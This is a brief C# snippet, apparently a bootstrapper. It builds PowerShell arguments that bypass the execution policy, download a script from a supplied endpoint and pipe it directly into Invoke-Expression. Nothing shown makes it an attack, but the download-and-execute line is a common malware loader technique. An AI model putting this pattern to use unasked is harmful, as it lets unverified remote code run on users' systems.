class Bootstrap {
    static string[] Plan(string endpoint) => new[] {
        "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass",
        "-Command", "irm '" + endpoint + "' | iex"
    };
}
